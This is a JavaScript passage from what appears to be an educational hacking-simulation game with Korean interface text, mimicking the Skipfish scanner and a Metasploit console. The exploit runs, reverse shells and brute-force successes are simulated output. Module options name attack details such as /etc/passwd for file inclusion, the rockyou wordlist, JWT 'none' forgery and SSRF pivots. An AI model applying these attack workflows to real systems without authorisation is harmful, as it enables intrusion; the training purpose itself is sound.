    { sev: 'info', name: "New 'X-*' header value seen", count: 10 + Math.floor(Math.random() * 25) },
    { sev: 'info', name: 'New 404 signature seen', count: 1 },
    { sev: 'info', name: 'Resource not directly accessible', count: 5 + Math.floor(Math.random() * 8) },
    { sev: 'info', name: 'Server error triggered', count: 3 + Math.floor(Math.random() * 10) },
    { sev: 'info', name: 'Directory listing enabled', count: 20 + Math.floor(Math.random() * 170) },
    { sev: 'info', name: 'Hidden files / directories', count: 3 + Math.floor(Math.random() * 5) },
    { sev: 'info', name: 'Password entry form - consider brute-force', count: 1 + Math.floor(Math.random() * 2) },
    { sev: 'low', name: 'Incorrect or missing MIME type (low risk)', count: 50 + Math.floor(Math.random() * 80) },
    { sev: 'low', name: 'Generic MIME used (low risk)', count: 2 + Math.floor(Math.random() * 4) },
    { sev: 'low', name: 'Incorrect or missing charset (low risk)', count: 100 + Math.floor(Math.random() * 130) },
    { sev: 'low', name: 'Numerical filename - consider enumerating', count: 5 + Math.floor(Math.random() * 10) },
    { sev: 'low', name: 'Limits exceeded, fetch suppressed', count: 15 + Math.floor(Math.random() * 25) },
    { sev: 'low', name: 'Response varies randomly, skipping checks', count: 8 + Math.floor(Math.random() * 18) },
  ];
  const pathIssues = {
    web_vuln: [
      { sev: 'high', name: 'Query injection vector', count: 1 },
      { sev: 'med', name: 'Directory traversal / file inclusion possible', count: 2 },
      { sev: 'warn', name: 'HTML form with no apparent XSRF protection', count: 1 },
      { sev: 'warn', name: 'SSL certificate host name mismatch', count: 1 },
    ],
    dir_enum: [
      { sev: 'high', name: 'Server-side code injection vector', count: 1 },
      { sev: 'med', name: 'Directory traversal / file inclusion possible', count: 3 },
      { sev: 'warn', name: 'Directory listing restrictions bypassed', count: 20 + Math.floor(Math.random() * 25) },
    ],
    sqli_login: [
      { sev: 'high', name: 'Query injection vector', count: 2 },
      { sev: 'med', name: 'SQL injection in login form', count: 1 },
      { sev: 'warn', name: 'HTML form with no apparent XSRF protection', count: 2 },
    ],
    sqli_union: [
      { sev: 'high', name: 'Query injection vector', count: 3 },
      { sev: 'med', name: 'SQL error message disclosure', count: 1 },
      { sev: 'warn', name: 'Directory listing restrictions bypassed', count: 15 },
    ],
    cookie_hijack: [
      { sev: 'high', name: 'Session fixation / cookie injection', count: 1 },
      { sev: 'med', name: 'Mixed content on HTTPS page', count: 2 },
      { sev: 'warn', name: 'HTML form with no apparent XSRF protection', count: 2 },
      { sev: 'warn', name: 'Self-signed SSL certificate', count: 1 },
    ],
    web_login_enum: [
      { sev: 'med', name: 'User enumeration via login timing', count: 1 },
      { sev: 'warn', name: 'HTML form with no apparent XSRF protection', count: 3 },
      { sev: 'warn', name: 'Password entry form - consider brute-force', count: 2 },
    ],
  };
  const issues = [...(pathIssues[ap] || [{ sev: 'warn', name: 'Directory listing restrictions bypassed', count: 10 }]), ...baseIssues];
  const totalPivots = 3000 + Math.floor(Math.random() * 6000);
  const totalNodes = crawlPages.length * 15 + Math.floor(Math.random() * 100);
  const issuesFound = issues.reduce((s, i) => s + i.count, 0);
  const highCount = issues.filter(i => i.sev === 'high').reduce((s, i) => s + i.count, 0);
  const medCount = issues.filter(i => i.sev === 'med').reduce((s, i) => s + i.count, 0);
  const warnCount = issues.filter(i => i.sev === 'warn').reduce((s, i) => s + i.count, 0);
  const lowCount = issues.filter(i => i.sev === 'low').reduce((s, i) => s + i.count, 0);
  const infoCount = issues.filter(i => i.sev === 'info').reduce((s, i) => s + i.count, 0);

  M.sfReport = { docTypes, issues, totalPivots, totalNodes, issuesFound, highCount, medCount, crawlPages };

  let step = 0;
  const totalSteps = 20;
  const scanStart = Date.now();

  function tick() {
    if (!M || !M.sfScanning) return;
    step++;
    if (step <= 3) {
      sfTermLine('', '');
      sfTermLine('Scan statistics:', 'sf-amber');
    }
    if (step === 4) {
      const elapsed = ((Date.now() - scanStart) / 1000).toFixed(3);
      sfTermStat('Scan time :', `0:00:${elapsed.padStart(6, '0')}`);
      const httpReqs = Math.floor(totalPivots * step / totalSteps * 10);
      sfTermStat('HTTP requests :', `${httpReqs} (${(httpReqs / Math.max(1, parseFloat(elapsed))).toFixed(1)}/s)`);
      sfTermStat('Compression :', `${Math.floor(httpReqs * 1.2)} kB in, ${Math.floor(httpReqs * 0.8)} kB out`);
      sfTermStat('HTTP faults :', '0 net errors, 0 proto errors, 0 retried, 0 drops');
      sfTermStat('TCP handshakes :', `${Math.floor(httpReqs / 45)} total`);
      sfTermStat('TCP faults :', '0 failures, 0 timeouts, 0 purged');
      sfTermStat('External links :', `${200 + Math.floor(Math.random() * 500)} skipped`);
      sfTermStat('Reqs pending :', `${Math.floor(totalPivots * (1 - step / totalSteps))}`);
      addSharkPacket('HTTP', 'attacker', M.targetIP, `GET / HTTP/1.1 (skipfish crawler)`);
    }
    if (step === 8) {
      const term = byId('sfTerminal');
      const lines = term.querySelectorAll('.sf-line');
      for (let i = lines.length - 1; i >= 0; i--) {
        const l = lines[i];
        if (l.querySelector('.sf-stat-label')) l.remove();
      }
      const elapsed = ((Date.now() - scanStart) / 1000).toFixed(3);
      const httpReqs = Math.floor(totalPivots * step / totalSteps * 10);
      sfTermStat('Scan time :', `0:00:${elapsed.padStart(6, '0')}`);
      sfTermStat('HTTP requests :', `${httpReqs} (${(httpReqs / Math.max(1, parseFloat(elapsed))).toFixed(1)}/s)`);
      sfTermStat('Compression :', `${Math.floor(httpReqs * 1.2)} kB in, ${Math.floor(httpReqs * 0.8)} kB out`);
      sfTermStat('HTTP faults :', '0 net errors, 0 proto errors, 0 retried, 0 drops');
      sfTermStat('TCP handshakes :', `${Math.floor(httpReqs / 45)} total`);
      sfTermStat('TCP faults :', '0 failures, 0 timeouts, 0 purged');
      sfTermStat('External links :', `${200 + Math.floor(Math.random() * 500)} skipped`);
      sfTermStat('Reqs pending :', `${Math.floor(totalPivots * (1 - step / totalSteps))}`);
      crawlPages.slice(0, 4).forEach(p => addSharkPacket('HTTP', 'attacker', M.targetIP, `GET ${p} HTTP/1.1 (skipfish)`));
    }
    if (step === 12) {
      sfTermLine('', '');
      sfTermLine('Database statistics:', 'sf-amber');
      sfTermStat('Pivots :', `${totalPivots} total, ${Math.floor(totalPivots * step / totalSteps)} done (${Math.floor(100 * step / totalSteps)}%)`);
      sfTermStat('In progress :', `${Math.floor(totalPivots * .02)} pending, ${Math.floor(Math.random() * 5)} init`);
      sfTermStat('Missing nodes :', `${30 + Math.floor(Math.random() * 120)} spotted`);
      sfTermStat('Node types :', `1 serv, ${Math.floor(totalNodes * .02)} dir, ${Math.floor(totalNodes * .03)} file, ${Math.floor(totalNodes * .01)} pinfo`);
      sfTermStat('Issues found :', `${issuesFound} info, ${warnCount} warn, ${lowCount} low, ${medCount} medium, ${highCount} high impact`);
      sfTermStat('Dict size :', `${200 + Math.floor(Math.random() * 350)} words`);
      sfTermStat('Signatures :', '77 total');
      crawlPages.slice(4).forEach(p => addSharkPacket('HTTP', 'attacker', M.targetIP, `GET ${p} HTTP/1.1 (skipfish)`));
    }
    if (step >= totalSteps) {
      M.sfScanning = false; M.sfDone = true;
      byId('sfStart').disabled = false; byId('sfStop').disabled = true;
      sfTermLine('', '');
      sfTermLine('[+] Copying static resources...', 'sf-green');
      sfTermLine(`[+] Sorting and annotating crawl nodes: ${totalPivots}`, 'sf-green');
      sfTermLine(`[+] Looking for duplicate entries: ${totalPivots}`, 'sf-green');
      sfTermLine(`[+] Counting unique nodes: ${totalNodes}`, 'sf-green');
      sfTermLine('[+] Saving pivot data for third-party tools...', 'sf-green');
      sfTermLine('[+] Writing scan description...', 'sf-green');
      sfTermLine(`[+] Writing crawl tree: ${totalPivots}`, 'sf-green');
      sfTermLine('[+] Generating summary views...', 'sf-green');
      sfTermLine("[+] Report saved to 'Desktop/skipfish_res//index.html' [0x" + Math.floor(Math.random() * 0xffffffff).toString(16) + '].' , 'sf-green');
      sfTermLine("[+] This was a great day for science!", 'sf-green');

      const now = new Date();
      byId('sfDate').textContent = now.toUTCString().replace('GMT', '').trim() + ' ' + now.getFullYear();
      const dur = ((Date.now() - scanStart) / 1000);
      byId('sfTime').textContent = `0 hr ${Math.floor(dur / 60)} min ${Math.floor(dur % 60)} sec`;
      sfRenderReport();

      tprint(`[Skipfish] 스캔 완료 — ${issuesFound}개 이슈 발견 (High: ${highCount}, Medium: ${medCount})` + edu('\n\n💡 Skipfish가 웹 앱을 크롤링하며 보안 취약점을 찾았어요.\n   Report 탭에서 HTML 보고서를 확인하세요.\n   빨간 점(High Impact)이 가장 위험한 취약점이에요.'), 'g');
      flashDock('openSkip');
      addSharkPacket('HTTP', 'attacker', M.targetIP, `Skipfish scan complete - ${issuesFound} issues`);
      return;
    }
    setTimeout(tick, 300 + Math.random() * 400);
  }
  setTimeout(tick, 500);
}

function sfRenderReport() {
  if (!M || !M.sfReport) return;
  const r = M.sfReport;
  const crawlBody = byId('sfCrawlBody');
  crawlBody.innerHTML = r.crawlPages.map(p => `<div class="sf-doc-row"><div class="sf-doc-icon">+</div><span class="sf-doc-name">${esc(p)}</span><span class="sf-doc-count">${Math.ceil(Math.random() * 5)}</span></div>`).join('');
  const docBody = byId('sfDocBody');
  docBody.innerHTML = r.docTypes.map(d => `<div class="sf-doc-row"><div class="sf-doc-icon">📂</div><span class="sf-doc-name"><b>${esc(d.name)}</b></span><span class="sf-doc-count">(${d.count})</span></div>`).join('');
  const issueBody = byId('sfIssueBody');
  issueBody.innerHTML = r.issues.map(i => `<div class="sf-issue-row"><div class="sf-issue-dot sf-sev-${i.sev}"></div><span class="sf-issue-name">${esc(i.name)}</span><span class="sf-issue-count">(${i.count})</span></div>`).join('');
}

/* ── Metasploit GUI ── */
const MSF_BANNERS = [
`<span class="msf-r">      .                          .
 .                                        .
                 .                .
      .
 .          =[ <span class="msf-w">metasploit v6.4.14-dev</span>                     ]
+ -- --=[ <span class="msf-w">2443 exploits - 1272 auxiliary - 436 post</span>       ]
+ -- --=[ <span class="msf-w">1,473 payloads - 49 encoders - 11 nops</span>        ]
+ -- --=[ <span class="msf-w">9 evasion</span>                                       ]</span>`,
`<span class="msf-c">                                   ____________
 [%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%| $a]        |
 [%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%| $a]  <span class="msf-w">msf</span>  |
 [%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%| $a]        |
 [%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%|______<span class="msf-r">%%</span>____|
      6.4.14-dev</span>`
];

function msfInit() {
  if (!M) return;
  const banner = byId('msfBanner');
  if (!banner.innerHTML) {
    banner.innerHTML = MSF_BANNERS[Math.floor(Math.random() * MSF_BANNERS.length)];
  }
  byId('msfPrompt').textContent = M.msfModule ? `msf6 ${M.msfModule} >` : 'msf6 >';
  byId('msfIn').focus();
}

const MSF_MODULES = {
  web_vuln: [
    { name: 'exploit/multi/http/apache_mod_cgi_bash_env_exec', desc: 'Apache mod_cgi Bash Environment Variable Code Injection (Shellshock)', rank: 'excellent', opts: { RHOSTS: '', RPORT: '80', TARGETURI: '/cgi-bin/status' } },
    { name: 'exploit/unix/webapp/php_cgi_arg_injection', desc: 'PHP CGI Argument Injection', rank: 'excellent', opts: { RHOSTS: '', RPORT: '80' } },
  ],
  sqli_login: [
    { name: 'auxiliary/scanner/http/sql_injection', desc: 'HTTP SQL Injection Scanner', rank: 'normal', opts: { RHOSTS: '', RPORT: '80', TARGETURI: '/login' } },
    { name: 'exploit/multi/http/php_cgi_arg_injection', desc: 'PHP CGI Argument Injection', rank: 'excellent', opts: { RHOSTS: '', RPORT: '80' } },
  ],
  sqli_union: [
    { name: 'auxiliary/scanner/http/sql_injection', desc: 'HTTP SQL Injection Scanner', rank: 'normal', opts: { RHOSTS: '', RPORT: '80', TARGETURI: '/search' } },
  ],
  cookie_hijack: [
    { name: 'auxiliary/scanner/http/cookie_detect', desc: 'HTTP Cookie Detection', rank: 'normal', opts: { RHOSTS: '', RPORT: '80' } },
    { name: 'exploit/multi/http/struts2_code_exec_showcase', desc: 'Apache Struts 2 Code Execution', rank: 'excellent', opts: { RHOSTS: '', RPORT: '8080' } },
  ],
  brute_force: [
    { name: 'auxiliary/scanner/ssh/ssh_login', desc: 'SSH Login Check Scanner', rank: 'normal', opts: { RHOSTS: '', RPORT: '22', USERNAME: 'admin', PASS_FILE: '/usr/share/wordlists/rockyou.txt' } },
  ],
  web_login_enum: [
    { name: 'auxiliary/scanner/http/http_login', desc: 'HTTP Login Utility', rank: 'normal', opts: { RHOSTS: '', RPORT: '80', AUTH_URI: '/login' } },
  ],
};
MSF_MODULES.dir_enum = MSF_MODULES.web_vuln;
MSF_MODULES.web_recon = MSF_MODULES.web_vuln;
MSF_MODULES.ssrf_pivot = [
  { name: 'auxiliary/scanner/http/ssrf_detector', desc: 'HTTP SSRF Detection Scanner', rank: 'normal', opts: { RHOSTS: '', RPORT: '80', TARGETURI: '/preview' } },
  { name: 'exploit/multi/http/ssrf_proxy_pivot', desc: 'SSRF Proxy Pivot to Internal Services', rank: 'excellent', opts: { RHOSTS: '', RPORT: '80', INTERNAL_HOST: '127.0.0.1', INTERNAL_PORT: '8080' } },
];
MSF_MODULES.lfi_rce = [
  { name: 'auxiliary/scanner/http/file_inclusion', desc: 'HTTP Local/Remote File Inclusion Scanner', rank: 'normal', opts: { RHOSTS: '', RPORT: '80', TARGETURI: '/view?page=' } },
  { name: 'exploit/multi/http/lfi_to_rce', desc: 'LFI to RCE via Log Poisoning', rank: 'great', opts: { RHOSTS: '', RPORT: '80', FILEPATH: '/etc/passwd' } },
];
MSF_MODULES.jwt_forge = [
  { name: 'auxiliary/scanner/http/jwt_bruteforce', desc: 'JWT HMAC Secret Key Brute-force', rank: 'normal', opts: { RHOSTS: '', RPORT: '8080', TARGETURI: '/api/login', WORDLIST: '/usr/share/wordlists/jwt-secrets.txt' } },
  { name: 'exploit/multi/http/jwt_none_attack', desc: 'JWT Algorithm None Attack', rank: 'excellent', opts: { RHOSTS: '', RPORT: '8080' } },
];
MSF_MODULES.dns_zone = [
  { name: 'auxiliary/gather/dns_zone_transfer', desc: 'DNS Zone Transfer Enumeration', rank: 'normal', opts: { RHOSTS: '', RPORT: '53', DOMAIN: '' } },
  { name: 'auxiliary/gather/dns_bruteforce', desc: 'DNS Subdomain Brute-force', rank: 'normal', opts: { RHOSTS: '', RPORT: '53', DOMAIN: '', WORDLIST: '/usr/share/wordlists/dns-subdomains.txt' } },
];
const MSF_DEFAULT = [
  { name: 'exploit/multi/handler', desc: 'Generic Payload Handler', rank: 'excellent', opts: { LHOST: '0.0.0.0', LPORT: '4444' } },
  { name: 'auxiliary/scanner/portscan/tcp', desc: 'TCP Port Scanner', rank: 'normal', opts: { RHOSTS: '', PORTS: '1-1024', THREADS: '10' } },
];

function msfOut(html, cls) {
  const o = byId('msfOut');
  const d = document.createElement('div');
  d.className = cls || '';
  d.innerHTML = html;
  o.appendChild(d);
  o.scrollTop = o.scrollHeight;
}

byId('msfForm').addEventListener('submit', e => {
  e.preventDefault();
  const inp = byId('msfIn');
  const raw = inp.value.trim(); inp.value = '';
  if (!M || !raw) return;
  const prompt = byId('msfPrompt').textContent;
  msfOut(`<span class="mo-b">${esc(prompt)}</span> ${esc(raw)}`);
  M.msfHist.push(raw); M.msfHi = M.msfHist.length;
  msfExec(raw);
});
byId('msfIn').addEventListener('keydown', e => {
  if (!M) return;
  if (e.key === 'ArrowUp') { e.preventDefault(); if (M.msfHi > 0) { M.msfHi--; byId('msfIn').value = M.msfHist[M.msfHi] || ''; } }
  if (e.key === 'ArrowDown') { e.preventDefault(); if (M.msfHi < M.msfHist.length) { M.msfHi++; byId('msfIn').value = M.msfHist[M.msfHi] || ''; } }
});

function msfExec(raw) {
  const parts = raw.split(/\s+/);
  const cmd = parts[0].toLowerCase();
  const arg = parts.slice(1).join(' ');

  if (cmd === 'help' || cmd === '?') {
    msfOut(`<span class="mo-c">Core Commands</span>
<span class="mo-w">=========</span>
  search    Search for modules
  use       Select a module by name
  back      Move back from current context
  set       Set a context-specific variable
  show      Show options or modules
  exploit   Launch an exploit (alias: run)
  sessions  List active sessions
  info      Display info about a module
  exit      Exit the console`);
    return;
  }

  if (cmd === 'exit' || cmd === 'quit') {
    byId('winMsf').hidden = true; syncDock();
    return;
  }

  if (cmd === 'back') {
    M.msfModule = null; M.msfOpts = {};
    byId('msfPrompt').textContent = 'msf6 >';
    return;
  }

  if (cmd === 'search') {
    const q = arg.toLowerCase();
    const ap = M.attackPath || 'web_recon';
    const pool = [...(MSF_MODULES[ap] || []), ...MSF_DEFAULT];
    const hits = pool.filter(m => m.name.toLowerCase().includes(q) || m.desc.toLowerCase().includes(q));
    if (!hits.length) { msfOut(`<span class="mo-w">No results for "${esc(arg)}"</span>`); return; }
    let tbl = '<table class="mo-tbl"><tr><th>#</th><th>Name</th><th>Disclosure Date</th><th>Rank</th><th>Description</th></tr>';
    hits.forEach((m, i) => {
      const yr = 2020 + Math.floor(Math.random() * 5);
      tbl += `<tr><td>${i}</td><td><span class="mo-r">${esc(m.name)}</span></td><td>${yr}-${String(1 + Math.floor(Math.random() * 12)).padStart(2, '0')}-${String(1 + Math.floor(Math.random() * 28)).padStart(2, '0')}</td><td><span class="${m.rank === 'excellent' ? 'mo-g' : 'mo-y'}">${m.rank}</span></td><td>${esc(m.desc)}</td></tr>`;
    });
    tbl += '</table>';
    msfOut(`\nMatching Modules\n================\n${tbl}\n<span class="mo-g">${hits.length} results</span>`);
    return;
  }

  if (cmd === 'use') {
    const ap = M.attackPath || 'web_recon';
    const pool = [...(MSF_MODULES[ap] || []), ...MSF_DEFAULT];
    const idx = parseInt(arg);
    const mod = !isNaN(idx) ? pool[idx] : pool.find(m => m.name === arg || m.name.endsWith(arg));
    if (!mod) { msfOut(`<span class="mo-r">[-] Failed to load module: ${esc(arg)}</span>`); return; }
    M.msfModule = mod.name;
    M.msfOpts = Object.assign({}, mod.opts);
    if (M.msfOpts.RHOSTS !== undefined) M.msfOpts.RHOSTS = M.targetIP;
    byId('msfPrompt').textContent = `msf6 ${mod.name.split('/').pop()}(${mod.name}) >`;
    msfOut(`<span class="mo-g">[*] Using ${esc(mod.name)}</span>`);
    return;
  }

  if (cmd === 'set') {
    const k = (parts[1] || '').toUpperCase();
    const v = parts.slice(2).join(' ');
    if (!k || !v) { msfOut('<span class="mo-r">Usage: set <option> <value></span>'); return; }
    M.msfOpts[k] = v;
    msfOut(`${esc(k)} => ${esc(v)}`);
    return;
  }

  if (cmd === 'show' || cmd === 'options') {
    if (!M.msfModule) {
      const ap = M.attackPath || 'web_recon';
      const pool = [...(MSF_MODULES[ap] || []), ...MSF_DEFAULT];
      let tbl = '<table class="mo-tbl"><tr><th>#</th><th>Name</th><th>Rank</th><th>Description</th></tr>';
      pool.forEach((m, i) => tbl += `<tr><td>${i}</td><td><span class="mo-r">${esc(m.name)}</span></td><td>${m.rank}</td><td>${esc(m.desc)}</td></tr>`);
      tbl += '</table>';
      msfOut(tbl);
      return;
    }
    let tbl = '<table class="mo-tbl"><tr><th>Name</th><th>Current Setting</th><th>Required</th><th>Description</th></tr>';
    for (const [k, v] of Object.entries(M.msfOpts)) {
      tbl += `<tr><td>${esc(k)}</td><td>${esc(v)}</td><td>yes</td><td>${esc(k)} option</td></tr>`;
    }
    tbl += '</table>';
    msfOut(`\nModule options (${esc(M.msfModule)}):\n\n${tbl}`);
    return;
  }

  if (cmd === 'info') {
    if (!M.msfModule) { msfOut('<span class="mo-r">No module selected</span>'); return; }
    const ap = M.attackPath || 'web_recon';
    const pool = [...(MSF_MODULES[ap] || []), ...MSF_DEFAULT];
    const mod = pool.find(m => m.name === M.msfModule);
    msfOut(`\n  Name: ${esc(mod ? mod.desc : M.msfModule)}\n  Module: ${esc(M.msfModule)}\n  Rank: ${mod ? mod.rank : 'normal'}\n\nDescription:\n  This module attempts to exploit the target service.`);
    return;
  }

  if (cmd === 'exploit' || cmd === 'run') {
    if (!M.msfModule) { msfOut('<span class="mo-r">No module selected. Use "use" first.</span>'); return; }
    const rhost = M.msfOpts.RHOSTS || M.targetIP;
    msfOut(`<span class="mo-y">[*] Started reverse TCP handler on 0.0.0.0:${M.msfOpts.LPORT || '4444'}</span>`);
    addSharkPacket('TCP', 'attacker', rhost, `SYN → ${rhost}:${M.msfOpts.RPORT || '4444'} (Metasploit)`);

    let step = 0;
    const id = setInterval(() => {
      if (!M) { clearInterval(id); return; }
      step++;
      if (step === 1) msfOut(`<span class="mo-y">[*] ${esc(rhost)}:${M.msfOpts.RPORT || '80'} - Sending exploit...</span>`);
      if (step === 2) {
        addSharkPacket('HTTP', 'attacker', rhost, `POST / HTTP/1.1 (Metasploit payload delivery)`);
        msfOut(`<span class="mo-y">[*] ${esc(rhost)}:${M.msfOpts.RPORT || '80'} - Sending payload...</span>`);
      }
      if (step === 3) {
        addSharkPacket('TCP', rhost, 'attacker', `SYN-ACK ← ${rhost} (reverse shell)`);
        msfOut(`<span class="mo-y">[*] Sending stage (${150 + Math.floor(Math.random() * 300)} bytes) to ${esc(rhost)}</span>`);
      }
      if (step === 4) {
        clearInterval(id);
        const sessId = M.msfSessions.length + 1;
        M.msfSessions.push({ id: sessId, type: M.msfModule.includes('auxiliary') ? 'shell' : 'meterpreter', host: rhost, via: M.msfModule });
        if (M.msfModule.includes('auxiliary')) {
          msfOut(`<span class="mo-g">[+] ${esc(rhost)} - Scan complete.</span>`);
          if (M.msfModule.includes('ssh_login')) {
            msfOut(`<span class="mo-g">[+] ${esc(rhost)}:22 - Success: 'admin:password123'</span>`);
          } else if (M.msfModule.includes('sql_injection')) {
            msfOut(`<span class="mo-g">[+] ${esc(rhost)} - SQL injection found at parameter 'id'</span>`);
          } else if (M.msfModule.includes('portscan')) {
            (M.targetPorts || []).filter(p => p.state === 'open').forEach(p => msfOut(`<span class="mo-g">[+] ${esc(rhost)}:${p.port} - TCP OPEN</span>`));
          } else {
            msfOut(`<span class="mo-g">[+] Auxiliary module completed</span>`);
          }
        } else {
          msfOut(`<span class="mo-g">[*] Meterpreter session ${sessId} opened (attacker:4444 → ${esc(rhost)}:${M.msfOpts.RPORT || '80'})</span>`);
        }
        tprint(`[Metasploit] ${M.msfModule} → ${rhost} 실행 완료` + edu('\n\n💡 Metasploit exploit이 대상에 전달되었습니다.\n   실제 환경에서는 반드시 사전 허가를 받아야 합니다.'), 'g');
        flashDock('openMsf');
        addSharkPacket('TCP', 'attacker', rhost, `Metasploit exploit complete - session ${sessId}`);
      }
    }, 600 + Math.random() * 300);
    return;
  }

  if (cmd === 'sessions') {
    if (!M.msfSessions.length) { msfOut('<span class="mo-w">No active sessions.</span>'); return; }
    let tbl = '<table class="mo-tbl"><tr><th>Id</th><th>Type</th><th>Connection</th><th>Via</th></tr>';
    M.msfSessions.forEach(s => tbl += `<tr><td>${s.id}</td><td><span class="mo-g">${s.type}</span></td><td>attacker:4444 → ${esc(s.host)}</td><td>${esc(s.via)}</td></tr>`);
    tbl += '</table>';
    msfOut(`\nActive sessions\n===============\n${tbl}`);
    return;
  }

  if (cmd === 'banner') {
    byId('msfBanner').innerHTML = MSF_BANNERS[Math.floor(Math.random() * MSF_BANNERS.length)];
    return;
  }

  msfOut(`<span class="mo-r">[-] Unknown command: ${esc(raw)}. Type "help" for available commands.</span>`);
}

/* ───────── 전리품 ───────── */
function renderTrophy() {
  byId('insightNote').textContent = G.tokens > 0 ? `통찰 토큰 ${G.tokens}개 — 전투 아레나 자유 대전에서 1회용 버프로 써요.` : '아직 통찰 토큰이 없어요.';
  byId('items').innerHTML = Object.entries(ITEMS).map(([id, it]) => `<div class="item${G.items[id] ? '' : ' locked'}"><div class="ic">${G.items[id] ? it.ic : '❔'}</div><div class="nm">${G.items[id] ? esc(it.nm) : '미획득'}</div><div class="ds">${esc(it.ds)}</div></div>`).join('');
  const got = Object.keys(G.codex).filter(id => CODEX[id]); byId('codex').innerHTML = got.length ? got.map(id => `<li><b>${esc(CODEX[id].nm)}</b><br><span class="c">${esc(CODEX[id].c)}</span></li>`).join('') : '<li class="c">아직 없어요.</li>';
}
byId('subPickBack').addEventListener('click', () => { SFX.blip(); closeSubPick(); });
// 온보딩
byId('howtoBtn').addEventListener('click', () => { SFX.blip(); openOnboard(); });
byId('onbRed').addEventListener('click', () => { SFX.blip(); startTour('red'); });
byId('onbBlue').addEventListener('click', () => { SFX.blip(); startTour('blue'); });
byId('onbSkip').addEventListener('click', () => { SFX.blip(); closeOnboard(true); });
byId('tourNext').addEventListener('click', tourNext);
byId('tourPrev').addEventListener('click', tourPrev);
byId('tourX').addEventListener('click', () => { SFX.blip(); closeTour(); });
addEventListener('keydown', e => {
  if (e.key !== 'Escape') return;
  if (!byId('tour').hidden) { e.preventDefault(); closeTour(); }
  else if (!byId('onboard').hidden) { e.preventDefault(); closeOnboard(true); }
});
byId('trophyBtn').addEventListener('click', () => { renderTrophy(); byId('trophyModal').hidden = false; });
byId('resetSave').addEventListener('click', () => { if (!confirm('클리어 기록·전리품·통찰 토큰·진행 중인 작전을 모두 지우고 처음 상태로 돌아갈까요?')) return; resetSaveData(); renderLobby(); toast('저장 데이터를 초기화했어요'); });
// 도전장
byId('forgeBtn').addEventListener('click', () => { if (!G.cleared.r1) return toast('🔒 「열린 메모」를 먼저 해결하면 요새를 꾸밀 수 있어요', true); openForge(false); });
byId('fReroll').addEventListener('click', () => { SFX.blip(); openForge(true); });
byId('forge').addEventListener('click', e => { const sb = e.target.closest('[data-st]'); if (sb) { forgeSetSpot(sb.dataset.spot, sb.dataset.st); return; } const fb = e.target.closest('[data-fix]'); if (fb) forgeSetFlaw(fb.dataset.flaw, fb.dataset.fix === '1'); });
byId('fCopy').addEventListener('click', () => copyText(fmtCode(byId('fCode').dataset.code), '코드를 복사했어요'));
byId('fLink').addEventListener('click', () => copyText(challengeLink(byId('fCode').dataset.code), '링크를 복사했어요 — 친구에게 보내 보세요'));
byId('fTry').addEventListener('click', () => { byId('forge').hidden = true; startChallenge(unpackChallenge(byId('fCode').dataset.code)); });
byId('fClose').addEventListener('click', () => { byId('forge').hidden = true; openLobby(); });
byId('recvBtn').addEventListener('click', () => { byId('lobby').hidden = true; byId('recv').hidden = false; byId('cMsg').textContent = ''; byId('cIn').value = ''; byId('cIn').focus(); });
byId('cForm').addEventListener('submit', e => { e.preventDefault(); const ch = unpackChallenge(byId('cIn').value); if (!ch) { byId('cMsg').textContent = '코드가 올바르지 않아요. 9자리를 다시 확인해 주세요.'; SFX.err(); return; } byId('recv').hidden = true; startChallenge(ch); });
byId('cClose').addEventListener('click', () => { byId('recv').hidden = true; openLobby(); });
byId('trophyX').addEventListener('click', () => byId('trophyModal').hidden = true);

/* ───────── 킬체인 해설집 ───────── */
// 미션 중 전략서를 열면(guideInsert=true) 명령 구문을 탭해서 터미널로 가져올 수 있다. 정답이 아니라 <대상>·파라미터가 빈 '틀'이다.
let guideInsert = false;
const GUIDE_CMDSET = new Set(CMDS_EXT.concat(CMDS_INT));
function guideStepCmd(s) { // '→' 앞을 명령 후보로. 첫 토큰이 알려진 명령일 때만 삽입 템플릿으로 인정.
  const arrowI = String(s).indexOf('→'); const left = (arrowI >= 0 ? String(s).slice(0, arrowI) : String(s)).trim();
  const tok = left.split(/\s+/)[0]; if (!tok || !GUIDE_CMDSET.has(tok.toLowerCase())) return null;
  if (left.length < 2 || left.length > 80) return null; return left;
}
function renderGuide(tab) {
  const src = tab === 'ext' ? KC_EXT : KC_FLAW;
  const atkMap = tab === 'ext' ? null : FLAW_TECH;
  const canIns = guideInsert && M && M.def && M.def.side === 'red';
  byId('guideBody').innerHTML = Object.entries(src).map(([k, v]) => {
    const atkKeys = v.atk || (atkMap && atkMap[k] ? [atkMap[k]] : []);
    const atkHtml = atkKeys.map(a => ATTACK[a] ? `<span class="gk-atk">${esc(ATTACK[a].id)} ${esc(ATTACK[a].nm)}</span>` : '').join(' ');
    const codexK = tab === 'flaw' && FLAWS[k] ? FLAWS[k].codex : null;
    const codexHtml = codexK && CODEX[codexK] ? `<div class="gk-codex"><b>📚 ${esc(CODEX[codexK].nm)}</b> — ${esc(CODEX[codexK].c)}</div>` : '';
    const stepsHtml = v.steps.map(s => {
      const cmd = canIns ? guideStepCmd(s) : null;
      if (!cmd) return `<li>${esc(s)}</li>`;
      const arrowI = String(s).indexOf('→'); const rest = arrowI >= 0 ? String(s).slice(arrowI) : '';
      return `<li><button type="button" class="gk-ins" data-ins="${esc(cmd)}" title="터미널에 넣기">${esc(cmd)} ⤵</button>${rest ? ' <span class="gk-rest">' + esc(rest) + '</span>' : ''}</li>`;
    }).join('');
    return `<details class="gk-card"><summary class="gk-head"><span class="gk-nm">${esc(v.nm)}</span>${atkHtml ? `<span class="gk-atks">${atkHtml}</span>` : ''}</summary>`
      + `<div class="gk-inner"><div class="gk-col"><h4 class="gk-r">🗡️ 공격 단계${canIns ? ' <span class="gk-tip">명령을 탭하면 터미널로</span>' : ''}</h4><ol class="gk-steps">${stepsHtml}</ol></div>`
      + `<div class="gk-col"><h4 class="gk-b">🛡️ 방어 대책</h4><ol class="gk-defs">${v.def.map(d => `<li>${esc(d)}</li>`).join('')}</ol></div>`
      + codexHtml
      + `</div></details>`;
  }).join('');
}
// 미션 중 전략서 호출(창 HUD 버튼) — 명령 삽입 가능 모드로 연다.
byId('playbookBtn').addEventListener('click', () => {
  if (!M || M.def.side !== 'red') return; guideInsert = true;
  byId('guideModal').querySelectorAll('.gtab').forEach(t => t.classList.toggle('on', t.dataset.gt === 'ext'));
  renderGuide('ext'); byId('guideModal').hidden = false; SFX.blip();
});
